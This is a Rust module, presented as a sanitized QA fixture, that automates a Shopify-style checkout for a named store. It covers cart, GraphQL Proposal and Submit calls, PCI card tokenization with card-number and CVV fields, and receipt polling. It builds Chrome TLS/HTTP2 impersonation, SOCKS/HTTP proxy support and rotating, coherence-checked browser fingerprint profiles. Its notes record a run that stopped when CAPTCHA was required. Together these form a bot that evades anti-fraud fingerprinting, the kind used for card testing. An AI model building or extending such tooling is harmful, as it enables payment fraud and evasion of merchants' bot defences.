//! Sanitized Rust fixture reconstructed from the 18 cURL captures in
//! `rust-sh/captures/curls/` (Minky Homecare synthetic QA checkout,
//! 2026-12-19), plus an offline-testable dynamic session/cookie capture layer.
//!
//! **Two layers live in this module:**
//!
//! 1. **Static sanitized fixture.** Every token, cookie, checkout id, address,
//!    name, email, phone, PAN, expiry, CVV, card BIN, fingerprint, signed
//!    handle and vault session id in [`FlowContext::default`], [`CardInput`]
//!    and the free request functions (`cart_add_multipart`, `proposal_initial`,
//!    ...) is a placeholder taken from the redacted capture files. Those free
//!    functions preserve the observed header names, JSON field names and
//!    encodings as wire-shape examples and must not be pointed at a real store
//!    or given real card data.
//! 2. **Dynamic capture layer.** [`CapturedCookieJar`], [`DynamicSession`]
//!    (alias [`CapturedSession`]), [`CapturedFields`] and [`SessionSnapshot`]
//!    capture cookies, session/checkout tokens, PCI/vault ids, Proposal/
//!    Submit/Poll metadata and redirect history from HTTP responses instead of
//!    relying on the static placeholders. `DynamicSession` owns a `wreq`
//!    `Client` built with Chrome TLS/HTTP2/header emulation (the Rust
//!    equivalent of curl_cffi `impersonate="chrome"`) and
//!    `redirect::Policy::none()`; it follows redirects manually (bounded by
//!    [`MAX_REDIRECTS`]), injecting the current jar cookies on every hop and
//!    recording `Set-Cookie`/`Location`.
//!
//! **Dependencies/features.** This file uses `wreq` (with
//! `redirect::Policy::none()`, `Url` from the `url` crate, and `wreq-util`
//! for the browser emulation profile; the `cookies` feature is *not*
//! required because the cookie jar is custom), `serde_json`, `flate2`, and
//! `tokio` for executing the async methods. Optional proxy support parses
//! HTTP/HTTPS/SOCKS formats strictly and wires `wreq::Proxy` into the client;
//! actually using SOCKS proxies at runtime requires wreq's optional `socks`
//! feature. No `Cargo.toml` is added to the repository. All unit tests are
//! offline; the async methods perform network I/O only when explicitly called
//! by a caller.
//!
//! **Browser impersonation + response decompression (required for live
//! callers).** Request builders advertise the observed
//! `accept-encoding: gzip, deflate, br, zstd`. Callers MUST enable wreq
//! response-decompression features `gzip`, `brotli`, `deflate`, and `zstd`
//! (e.g. `wreq = { version = "6.0.0-rc", features = ["json", "gzip",
//! "brotli", "deflate", "zstd"] }`, `wreq-util = "3.0.0-rc"`,
//! `url = "2"`). Without decompression, `CapturedResponse::text()` / `json()`
//! receive compressed bytes, so `capture_checkout_html` and
//! `capture_*_json` silently capture nothing. Callers of the free request
//! functions should build the client with [`build_impersonated_client`] /
//! [`chrome_emulation`] so TLS/HTTP2 fingerprints match Chrome.
//!
//! **Dynamic usage outline.**
//!
//! ```ignore
//! let mut session = DynamicSession::new(FlowContext::default())?;
//! session.cart_add_multipart().await?;
//! session.cart_page_document().await?;
//! session.checkout_open_post_cart().await?; // captures checkout URL + HTML
//! session.proposal(ProposalStage::Initial).await?;
//! // ... proposals, optionally tokenize via PCI /sessions ...
//! session.submit_for_completion().await?; // refreshes dynamic attempt_token
//! session.poll_for_receipt().await?;     // sets captcha_required on CAPTCHA_REQUIRED
//! let snap = session.snapshot();          // IDs + redacted cookies
//! println!("{snap}");                     // Debug/Display never print secrets
//! ```
//!
//! [`CapturedCookie`]/[`CapturedCookieJar`], [`DynamicSession`],
//! [`CapturedFields`], [`ResponseMeta`], [`RedirectHop`] and
//! [`SessionSnapshot`] all implement redacted `Debug`/`Display`; raw cookie
//! values are only returned by [`CapturedCookieJar::cookie_header_for`] for
//! request injection.
//!
//! Source curl mapping (one function per sanitized cURL file):
//!
//! | curl file | reqid | Rust function |
//! |---|---:|---|
//! | `01-cart-add.curl.txt` | 576 | [`cart_add_multipart`] |
//! | `02-cart-page-document.curl.txt` | 580 | [`cart_page_document`] |
//! | `03-checkout-open-post-cart.curl.txt` | 1062 | [`checkout_open_post_cart`] |
//! | `04-shopify-pay-accelerated-checkout.curl.txt` | 1300 | [`shopify_pay_accelerated_checkout`] |
//! | `05-proposal-initial.curl.txt` | 1408 | [`proposal_initial`] |
//! | `06-pci-card-fields-js.curl.txt` | 1409 | [`pci_card_fields_js`] |
//! | `07-pci-card-number-iframe.curl.txt` | 1455 | [`pci_card_number_iframe`] |
//! | `08-risk-prelude-signals.curl.txt` | 1670 | [`prelude_signals_placeholder`] |
//! | `09-proposal-buyer-identity.curl.txt` | 1678 | [`proposal_buyer_identity`] |
//! | `10-proposal-address.curl.txt` | 1721 | [`proposal_address`] |
//! | `11-atlas-address-predictions.curl.txt` | 1726 | [`atlas_address_predictions`] |
//! | `12-proposal-shipping-method.curl.txt` | 1819 | [`proposal_shipping_method`] |
//! | `13-proposal-shipping-confirm.curl.txt` | 1840 | [`proposal_shipping_confirm`] |
//! | `14-pci-sessions-tokenize.curl.txt` | 1868 | [`pci_sessions_tokenize`] |
//! | `15-submit-for-completion.curl.txt` | 1876 | [`submit_for_completion`] |
//! | `16-poll-for-receipt.curl.txt` | 1891 | [`poll_for_receipt`] |
//! | `17-hcaptcha-api.curl.txt` | 1907 | [`hcaptcha_api_js`] |
//! | `18-hcaptcha-checksiteconfig.curl.txt` | 1924 | [`hcaptcha_checksiteconfig`] |
//!
//! Observed outcome in the capture: `SubmitForCompletion` returned
//! `SubmitSuccess` / `ProcessingReceipt` (`pollDelay: 500`), then
//! `PollForReceipt` returned `FailedReceipt` with
//! `processingError.code = CAPTCHA_REQUIRED`, `hasOffsitePaymentMethod =
//! false` and `recoveryAction = null`. hCaptcha loaded afterwards; the run
//! stopped without solving or bypassing it. No charge, decline or 3DS was
//! observed.
//!
//! Notes on the sanitized curl files:
//! - Proposal and Submit request bodies were gzip-compressed in the browser.
//!   The curl files contain the decoded, sanitized JSON; [`gzip_json_body`]
//!   restores the observed `content-encoding: gzip` wire encoding.
//! - The Proposal curl at `05` is the initial Proposals; the browser emitted
//!   11 `Proposal` calls in total. The 5 Proposal functions here cover the
//!   5 sanitized representative curl bodies.
//! - `08-risk-prelude-signals` had a binary 747-byte body that was not
//!   decoded. [`prelude_signals_placeholder`] sends a clearly labelled
//!   placeholder compressed with deflate; it does not contain real signals.
//! - `02-cart-page-document`, `06-pci-card-fields-js` and
//!   `07-pci-card-number-iframe` are browser document/script GETs included
//!   for completeness.

use std::collections::{HashMap, HashSet};
use std::fmt;
use std::fs::{self, OpenOptions};
use std::future::Future;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use flate2::write::{DeflateEncoder, GzEncoder};
use flate2::Compression;
use serde_json::{json, Value};
use url::Url;
use wreq::header::{HeaderMap, HeaderName, HeaderValue};
use wreq::{Client, Method, Response, StatusCode};
use wreq_util::{Emulation, Platform, Profile};

/// Sanitized fixture error alias.
pub type Result<T> = std::result::Result<T, Box<dyn std::error::Error + Send + Sync>>;

fn invalid_input_error(message: impl Into<String>) -> Box<dyn std::error::Error + Send + Sync> {
    Box::new(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        message.into(),
    ))
}

/// Persisted GraphQL operation ids observed in `15-*`, `16-*` and all
/// Proposal captures (`05`, `09`, `10`, `12`, `13`).
pub const PROPOSAL_PERSISTED_ID: &str =
    "1433ee3650854eaa6d2437343d5bad58f33067e083bbefb7dd086c1ea260a14f";
pub const SUBMIT_PERSISTED_ID: &str =
    "c9e2c66ef96db115d6557b2e6d30f7d5bec8423e78841919697e0505f07e01d6";
pub const POLL_PERSISTED_ID: &str =
    "50d7865db6d41fc0344a0e93d655e6edca3aaa99b1ecbff21454854751358b79";

/// Receipt fragment copied verbatim from `rust-sh/ap.py` (`_RECEIPT_FRAGMENT`).
pub const AP_RECEIPT_DETAILS_FRAGMENT: &str = r###"fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"###;

/// Full `SubmitForCompletion` mutation copied verbatim from `rust-sh/ap.py`
/// (`MUTATION_SUBMIT`, including the appended receipt fragment).
pub const AP_MUTATION_SUBMIT: &str = r###"mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{code localizedMessage nonLocalizedMessage __typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails}__typename}...on TooManyRequests{__typename}...on TooManyAttempts{__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"###;

/// Full shipping `Proposal` query copied verbatim from `rust-sh/ap.py`
/// (`QUERY_PROPOSAL_SHIPPING`). Additive full GraphQL path; the persisted
/// `proposal_request_body` path above is unchanged.
pub const AP_QUERY_PROPOSAL_SHIPPING: &str = r###"query Proposal($sessionInput:SessionTokenInput!,$delivery:DeliveryTermsInput,$discounts:DiscountTermsInput,$payment:PaymentTermInput,$merchandise:MerchandiseTermInput,$buyerIdentity:BuyerIdentityTermInput,$taxes:TaxTermInput,$checkpointData:String,$queueToken:String,$reduction:ReductionInput,$availableRedeemables:AvailableRedeemablesInput,$tip:TipTermInput,$note:NoteInput,$localizationExtension:LocalizationExtensionInput,$nonNegotiableTerms:NonNegotiableTermsInput,$scriptFingerprint:ScriptFingerprintInput,$transformerFingerprintV2:String,$optionalDuties:OptionalDutiesInput,$attribution:AttributionInput,$captcha:CaptchaInput,$poNumber:String,$saleAttributions:SaleAttributionsInput,$alternativePaymentCurrency:AlternativePaymentCurrencyInput){session(sessionInput:$sessionInput){negotiate(input:{purchaseProposal:{delivery:$delivery,discounts:$discounts,payment:$payment,merchandise:$merchandise,buyerIdentity:$buyerIdentity,taxes:$taxes,reduction:$reduction,availableRedeemables:$availableRedeemables,tip:$tip,note:$note,poNumber:$poNumber,nonNegotiableTerms:$nonNegotiableTerms,localizationExtension:$localizationExtension,scriptFingerprint:$scriptFingerprint,transformerFingerprintV2:$transformerFingerprintV2,optionalDuties:$optionalDuties,attribution:$attribution,captcha:$captcha,saleAttributions:$saleAttributions,alternativePaymentCurrency:$alternativePaymentCurrency},checkpointData:$checkpointData,queueToken:$queueToken}){__typename result{__typename ...on NegotiationResultAvailable{checkpointData queueToken sessionToken sellerProposal{transformerFingerprintV2 merchandise{...on FilledMerchandiseTerms{taxesIncluded}} runningTotal{...on MoneyValueConstraint{value{amount currencyCode}}}total{...on MoneyValueConstraint{value{amount currencyCode}}}delivery{__typename ...on FilledDeliveryTerms{deliveryLines{availableDeliveryStrategies{__typename ...on CompleteDeliveryStrategy{handle title amount{...on MoneyValueConstraint{value{amount currencyCode}}}estimatedTimeInTransit{...on IntValueConstraint{value}}}}selectedDeliveryStrategy{__typename ...on CompleteDeliveryStrategy{handle title amount{...on MoneyValueConstraint{value{amount currencyCode}}}}}}}}tax{__typename ...on FilledTaxTerms{totalTaxAmount{...on MoneyValueConstraint{value{amount currencyCode}}}}}payment{__typename ...on FilledPaymentTerms{availablePaymentLines{paymentMethod{__typename ...on PaymentProvider{paymentMethodIdentifier name extensibilityDisplayName availablePresentmentCurrencies}...on CustomerCreditCardPaymentMethod{paymentMethodIdentifier displayLastDigits brand}}}}}__typename}}...on CheckpointDenied{redirectUrl}...on Throttled{pollAfter queueToken pollUrl}...on TooManyRequests{__typename}...on NegotiationResultFailed{__typename}}errors{code localizedMessage nonLocalizedMessage __typename}}}}"###;

/// Full delivery `Proposal` query copied verbatim from `rust-sh/ap.py`
/// (`QUERY_PROPOSAL_DELIVERY`, including the appended receipt fragment).
pub const AP_QUERY_PROPOSAL_DELIVERY: &str = r###"query Proposal($sessionInput:SessionTokenInput!,$delivery:DeliveryTermsInput,$discounts:DiscountTermsInput,$payment:PaymentTermInput,$merchandise:MerchandiseTermInput,$buyerIdentity:BuyerIdentityTermInput,$taxes:TaxTermInput,$checkpointData:String,$queueToken:String,$reduction:ReductionInput,$availableRedeemables:AvailableRedeemablesInput,$tip:TipTermInput,$note:NoteInput,$localizationExtension:LocalizationExtensionInput,$nonNegotiableTerms:NonNegotiableTermsInput,$scriptFingerprint:ScriptFingerprintInput,$transformerFingerprintV2:String,$optionalDuties:OptionalDutiesInput,$attribution:AttributionInput,$captcha:CaptchaInput,$poNumber:String,$saleAttributions:SaleAttributionsInput,$alternativePaymentCurrency:AlternativePaymentCurrencyInput){session(sessionInput:$sessionInput){negotiate(input:{purchaseProposal:{delivery:$delivery,discounts:$discounts,payment:$payment,merchandise:$merchandise,buyerIdentity:$buyerIdentity,taxes:$taxes,reduction:$reduction,availableRedeemables:$availableRedeemables,tip:$tip,note:$note,poNumber:$poNumber,nonNegotiableTerms:$nonNegotiableTerms,localizationExtension:$localizationExtension,scriptFingerprint:$scriptFingerprint,transformerFingerprintV2:$transformerFingerprintV2,optionalDuties:$optionalDuties,attribution:$attribution,captcha:$captcha,saleAttributions:$saleAttributions,alternativePaymentCurrency:$alternativePaymentCurrency},checkpointData:$checkpointData,queueToken:$queueToken}){__typename result{__typename ...on NegotiationResultAvailable{checkpointData queueToken sessionToken sellerProposal{transformerFingerprintV2 merchandise{...on FilledMerchandiseTerms{taxesIncluded}} runningTotal{...on MoneyValueConstraint{value{amount currencyCode}}}total{...on MoneyValueConstraint{value{amount currencyCode}}}delivery{__typename ...on FilledDeliveryTerms{deliveryLines{availableDeliveryStrategies{__typename ...on CompleteDeliveryStrategy{handle title amount{...on MoneyValueConstraint{value{amount currencyCode}}}estimatedTimeInTransit{...on IntValueConstraint{value}}}}selectedDeliveryStrategy{__typename ...on CompleteDeliveryStrategy{handle title amount{...on MoneyValueConstraint{value{amount currencyCode}}}}}}}}tax{__typename ...on FilledTaxTerms{totalTaxAmount{...on MoneyValueConstraint{value{amount currencyCode}}}}}payment{__typename ...on FilledPaymentTerms{availablePaymentLines{paymentMethod{__typename ...on PaymentProvider{paymentMethodIdentifier name extensibilityDisplayName availablePresentmentCurrencies}...on CustomerCreditCardPaymentMethod{paymentMethodIdentifier displayLastDigits brand}}}}}__typename}}...on CheckpointDenied{redirectUrl}...on Throttled{pollAfter queueToken pollUrl}...on TooManyRequests{__typename}...on SubmittedForCompletion{receipt{...ReceiptDetails}}...on NegotiationResultFailed{__typename}}errors{code localizedMessage nonLocalizedMessage __typename}}}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"###;

/// Full `PollForReceipt` query copied verbatim from `rust-sh/ap.py`.
pub const AP_QUERY_POLL: &str = r###"query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"###;

/// Observed Chrome 159 user agent from the sanitized capture.
pub const OBSERVED_USER_AGENT: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
pub const OBSERVED_CH_UA: &str =
    "\"Google Chrome\";v=\"159\", \"Not/A)Brand\";v=\"8\", \"Chromium\";v=\"159\"";
pub const OBSERVED_HCAPTCHA_SITEKEY: &str = "1f2623b1-eb19-4916-8b43-084a8a785b23";
pub const OBSERVED_HCAPTCHA_VERSION: &str = "e13bf770dc0932d26d39f47d8c0ea332061c858c";
pub const OBSERVED_SHOP_ID: &str = "85552726340";

fn has_header_break(value: &str) -> bool {
    value.contains('\r') || value.contains('\n')
}

fn primary_language_tag(value: &str) -> String {
    let first = value.split(',').next().unwrap_or("").trim();
    let first = first.split(';').next().unwrap_or("").trim();
    let first = first.split('-').next().unwrap_or("").trim();
    first.to_ascii_lowercase()
}

/// Browser family used for coherence checks on [`DeviceProfile`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum BrowserFamily {
    Chrome,
    Edge,
    Firefox,
    Safari,
}

impl BrowserFamily {
    pub fn as_str(self) -> &'static str {
        match self {
            BrowserFamily::Chrome => "chrome",
            BrowserFamily::Edge => "edge",
            BrowserFamily::Firefox => "firefox",
            BrowserFamily::Safari => "safari",
        }
    }

    /// Chromium-based browsers send `sec-ch-ua*` client hints; Firefox/Safari
    /// do not. Mixing a Safari/Firefox UA with `sec-ch-ua` is rejected as an
    /// impossible browser fingerprint.
    pub fn supports_client_hints(self) -> bool {
        matches!(self, BrowserFamily::Chrome | BrowserFamily::Edge)
    }
}

/// Coherent browser/device fingerprint profile. A profile swap replaces all
/// dependent headers (`User-Agent`, `sec-ch-ua*`, platform, Accept-Language)
/// together and counts as ONE experiment condition, never as several.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DeviceProfile {
    pub id: String,
    pub browser_family: BrowserFamily,
    pub browser_version: String,
    pub os_platform: String,
    pub user_agent: String,
    pub sec_ch_ua: Option<String>,
    pub sec_ch_ua_mobile: Option<String>,
    pub sec_ch_ua_platform: Option<String>,
    /// Accept-Language used on cart/asset/hcaptcha/PCI requests.
    pub accept_language: String,
    /// Accept-Language used on checkout GraphQL requests (observed `en-GB`).
    pub checkout_accept_language: String,
    /// Browser UI locale used for coherence checks.
    pub locale: String,
    /// IANA timezone (coherence metadata; baseline `Europe/London`).
    pub timezone: String,
}

impl DeviceProfile {
    /// Exact observed live Minky profile: Chrome 159 / Windows / en-US generic
    /// headers with en-GB checkout GraphQL headers. Keeps existing behavior
    /// byte-for-byte identical when used as the default.
    pub fn baseline() -> Self {
        Self {
            id: "baseline_chrome_159_windows".to_string(),
            browser_family: BrowserFamily::Chrome,
            browser_version: "159.0.0.0".to_string(),
            os_platform: "Windows".to_string(),
            user_agent: OBSERVED_USER_AGENT.to_string(),
            sec_ch_ua: Some(OBSERVED_CH_UA.to_string()),
            sec_ch_ua_mobile: Some("?0".to_string()),
            sec_ch_ua_platform: Some("\"Windows\"".to_string()),
            accept_language: "en-US,en;q=0.9".to_string(),
            checkout_accept_language: "en-GB".to_string(),
            locale: "en-US".to_string(),
            timezone: "Europe/London".to_string(),
        }
    }

    /// Single-condition header variant: Chrome 158 on Windows, otherwise
    /// identical locale/timezone to baseline.
    pub fn chrome_windows_v158() -> Self {
        let version = "158.0.0.0";
        let major = "158";
        Self {
            id: "chrome_158_windows".to_string(),
            browser_family: BrowserFamily::Chrome,
            browser_version: version.to_string(),
            os_platform: "Windows".to_string(),
            user_agent: format!(
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version} Safari/537.36"
            ),
            sec_ch_ua: Some(format!(
                "\"Google Chrome\";v=\"{major}\", \"Not/A)Brand\";v=\"8\", \"Chromium\";v=\"{major}\""
            )),
            sec_ch_ua_mobile: Some("?0".to_string()),
            sec_ch_ua_platform: Some("\"Windows\"".to_string()),
            accept_language: "en-US,en;q=0.9".to_string(),
            checkout_accept_language: "en-GB".to_string(),
            locale: "en-US".to_string(),
            timezone: "Europe/London".to_string(),
        }
    }

    /// Single-condition header variant: Firefox 135 on Windows (no
    /// `sec-ch-ua*`, coherent UA/Accept-Language).
    pub fn firefox_windows_135() -> Self {
        let version = "135.0";
        let major = "135";
        Self {
            id: "firefox_135_windows".to_string(),
            browser_family: BrowserFamily::Firefox,
            browser_version: version.to_string(),
            os_platform: "Windows".to_string(),
            user_agent: format!(
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{version}) Gecko/20100101 Firefox/{version}"
            ),
            sec_ch_ua: None,
            sec_ch_ua_mobile: None,
            sec_ch_ua_platform: None,
            accept_language: "en-US,en;q=0.5".to_string(),
            checkout_accept_language: "en-GB,en;q=0.5".to_string(),
            locale: "en-US".to_string(),
            timezone: "Europe/London".to_string(),
            // Keep `major` used for readability; validation checks UA/version.
        }
        .ensure_major_version(major)
    }

    /// Single-condition header variant: Safari 18.2 on macOS (no
    /// `sec-ch-ua*`, coherent UA/Accept-Language).
    pub fn safari_macos_18() -> Self {
        let version = "18.2";
        let major = "18";
        Self {
            id: "safari_18_macos".to_string(),
            browser_family: BrowserFamily::Safari,
            browser_version: version.to_string(),
            os_platform: "macOS".to_string(),
            user_agent: format!(
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{version} Safari/605.1.15"
            ),
            sec_ch_ua: None,
            sec_ch_ua_mobile: None,
            sec_ch_ua_platform: None,
            accept_language: "en-GB,en;q=0.9".to_string(),
            checkout_accept_language: "en-GB".to_string(),
            locale: "en-GB".to_string(),
            timezone: "Europe/London".to_string(),
        }
        .ensure_major_version(major)
    }

    fn ensure_major_version(mut self, major: &str) -> Self {
        if self.browser_version.split('.').next().unwrap_or("") != major {
            self.browser_version = format!("{}.0", major);
        }
        self
    }

    pub fn builtin_profiles() -> Vec<Self> {
        vec![
            Self::baseline(),
            Self::chrome_windows_v158(),
            Self::firefox_windows_135(),
            Self::safari_macos_18(),
        ]
    }

    pub fn major_version(&self) -> &str {
        self.browser_version.split('.').next().unwrap_or("").trim()
    }

    /// Returns every coherence problem for this profile (empty means valid).
    pub fn coherence_errors(&self) -> Vec<String> {
        let mut errors = Vec::new();
        let family = self.browser_family;
        let major = self.major_version();
        let ua = self.user_agent.as_str();
        let platform = self.os_platform.as_str();

        if self.id.trim().is_empty() {
            errors.push("profile id must not be empty".to_string());
        }
        if major.is_empty() || !major.chars().all(|c| c.is_ascii_digit()) {
            errors.push("browser_version must start with a numeric major version".to_string());
        }
        if ua.trim().is_empty() {
            errors.push("user_agent must not be empty".to_string());
        }
        if has_header_break(ua) {
            errors.push("user_agent must not contain header line breaks".to_string());
        }
        if self.locale.trim().is_empty() {
            errors.push("locale must not be empty".to_string());
        }
        if has_header_break(&self.locale) {
            errors.push("locale must not contain header line breaks".to_string());
        }
        if self.timezone.trim().is_empty() {
            errors.push("timezone must not be empty".to_string());
        } else if has_header_break(&self.timezone) {
            errors.push("timezone must not contain header line breaks".to_string());
        } else if !self.timezone.contains('/') && self.timezone != "UTC" && self.timezone != "GMT" {
            errors.push(
                "timezone must look like an IANA zone (e.g. Europe/London or UTC)".to_string(),
            );
        }
        for (name, value) in [
            ("accept_language", self.accept_language.as_str()),
            (
                "checkout_accept_language",
                self.checkout_accept_language.as_str(),
            ),
        ] {
            if value.trim().is_empty() {
                errors.push(format!("{name} must not be empty"));
            }
            if has_header_break(value) {
                errors.push(format!("{name} must not contain header line breaks"));
            }
            let language = primary_language_tag(value);
            let locale_language = primary_language_tag(&self.locale);
            if !language.is_empty() && !locale_language.is_empty() && language != locale_language {
                errors.push(format!(
                    "{name} primary language '{language}' does not match locale '{}'",
                    self.locale
                ));
            }
        }

        let ch_fields = [
            self.sec_ch_ua.as_deref(),
            self.sec_ch_ua_mobile.as_deref(),
            self.sec_ch_ua_platform.as_deref(),
        ];
        let any_ch = ch_fields.iter().any(|value| value.is_some());
        let all_ch = ch_fields.iter().all(|value| value.is_some());
        for value in ch_fields.into_iter().flatten() {
            if has_header_break(value) {
                errors.push("sec-ch-ua headers must not contain line breaks".to_string());
            }
        }

        let platform_supported = match platform {
            "Windows" => {
                if !ua.contains("Windows NT") {
                    errors.push("Windows profile user_agent lacks Windows NT".to_string());
                }
                true
            }
            "macOS" => {
                if !ua.contains("Macintosh") && !ua.contains("Mac OS X") {
                    errors.push("macOS profile user_agent lacks Macintosh/Mac OS X".to_string());
                }
                true
            }
            "Linux" => {
                if !ua.contains("Linux") || ua.contains("Android") {
                    errors.push(
                        "Linux profile user_agent must contain Linux and not Android".to_string(),
                    );
                }
                true
            }
            "Android" => {
                if !ua.contains("Android") {
                    errors.push("Android profile user_agent lacks Android".to_string());
                }
                true
            }
            "iOS" => {
                if !ua.contains("iPhone") && !ua.contains("iPad") {
                    errors.push("iOS profile user_agent lacks iPhone/iPad".to_string());
                }
                true
            }
            other => {
                errors.push(format!("unsupported os_platform '{other}'"));
                false
            }
        };

        match family {
            BrowserFamily::Chrome => {
                if !ua.contains(&format!("Chrome/{major}."))
                    && !ua.contains(&format!("Chrome/{major} "))
                {
                    errors.push(format!("Chrome UA does not match major version {major}"));
                }
                if ua.contains("Edg/") {
                    errors.push("Chrome profile user_agent must not contain Edg/".to_string());
                }
                if !all_ch {
                    errors.push("Chrome profile requires sec_ch_ua, sec_ch_ua_mobile and sec_ch_ua_platform".to_string());
                }
            }
            BrowserFamily::Edge => {
                if !ua.contains(&format!("Edg/{major}.")) {
                    errors.push(format!("Edge UA does not match major version {major}"));
                }
                if !all_ch {
                    errors.push("Edge profile requires all sec-ch-ua headers".to_string());
                }
            }
            BrowserFamily::Firefox => {
                if !ua.contains(&format!("Firefox/{major}.")) {
                    errors.push(format!("Firefox UA does not match major version {major}"));
                }
                if any_ch {
                    errors.push("Firefox profile must not send sec-ch-ua headers".to_string());
                }
            }
            BrowserFamily::Safari => {
                if !ua.contains(&format!("Version/{major}.")) || !ua.contains("Safari/") {
                    errors.push(format!(
                        "Safari UA does not match Version/{major} and Safari/"
                    ));
                }
                if ua.contains("Chrome/") || ua.contains("Chromium/") || ua.contains("Edg/") {
                    errors
                        .push("Safari profile user_agent must not contain Chrome/Edg".to_string());
                }
                if any_ch {
                    errors.push("Safari profile must not send sec-ch-ua headers".to_string());
                }
            }
        }

        if family.supports_client_hints() {
            if let Some(ch_ua) = self.sec_ch_ua.as_deref() {
                if !ch_ua.contains(&format!("v=\"{major}\"")) {
                    errors.push(format!(
                        "sec_ch_ua does not contain browser major version v=\"{major}\""
                    ));
                }
                let family_brand = match family {
                    BrowserFamily::Chrome => "\"Google Chrome\"",
                    BrowserFamily::Edge => "\"Microsoft Edge\"",
                    _ => "",
                };
                if !ch_ua.contains(family_brand) {
                    errors.push(format!("sec_ch_ua lacks expected brand {family_brand}"));
                }
            }
            if let Some(mobile) = self.sec_ch_ua_mobile.as_deref() {
                let expected_mobile = if matches!(platform, "Android" | "iOS") {
                    "?1"
                } else {
                    "?0"
                };
                if mobile != expected_mobile {
                    errors.push(format!(
                        "sec_ch_ua_mobile '{mobile}' inconsistent with platform '{platform}' (expected {expected_mobile})"
                    ));
                }
            }
            if platform_supported {
                if let Some(ch_platform) = self.sec_ch_ua_platform.as_deref() {
                    let expected = format!("\"{platform}\"");
                    if ch_platform != expected {
                        errors.push(format!(
                            "sec_ch_ua_platform '{ch_platform}' does not match os_platform '{platform}'"
                        ));
                    }
                }
            }
        } else if any_ch {
            errors.push(format!(
                "{} profile must not send sec-ch-ua headers",
                family.as_str()
            ));
        }

        errors
    }

    /// Validate profile coherence, returning an error without any secrets.
    pub fn validate(&self) -> Result<()> {
        let errors = self.coherence_errors();
        if errors.is_empty() {
            Ok(())
        } else {
            Err(invalid_input_error(format!(
                "incoherent device profile '{}': {}",
                self.id,
                errors.join("; ")
            )))
        }
    }

    /// Apply this profile's fingerprint headers to `headers`, using
    /// `accept_language` for this request class. For Chrome/Edge this sets
    /// User-Agent, Accept-Language and all three sec-ch-ua headers; for
    /// Firefox/Safari it sets User-Agent + Accept-Language and removes any
    /// stale sec-ch-ua headers.
    pub fn apply_to_headers(&self, headers: &mut HeaderMap, accept_language: &str) -> Result<()> {
        self.validate()?;
        if accept_language.trim().is_empty() || has_header_break(accept_language) {
            return Err(invalid_input_error(
                "accept-language must be non-empty and single-line",
            ));
        }
        set_header(headers, "user-agent", &self.user_agent)?;
        set_header(headers, "accept-language", accept_language)?;
        if let Some(ch_ua) = &self.sec_ch_ua {
            set_header(headers, "sec-ch-ua", ch_ua)?;
            if let Some(mobile) = &self.sec_ch_ua_mobile {
                set_header(headers, "sec-ch-ua-mobile", mobile)?;
            }
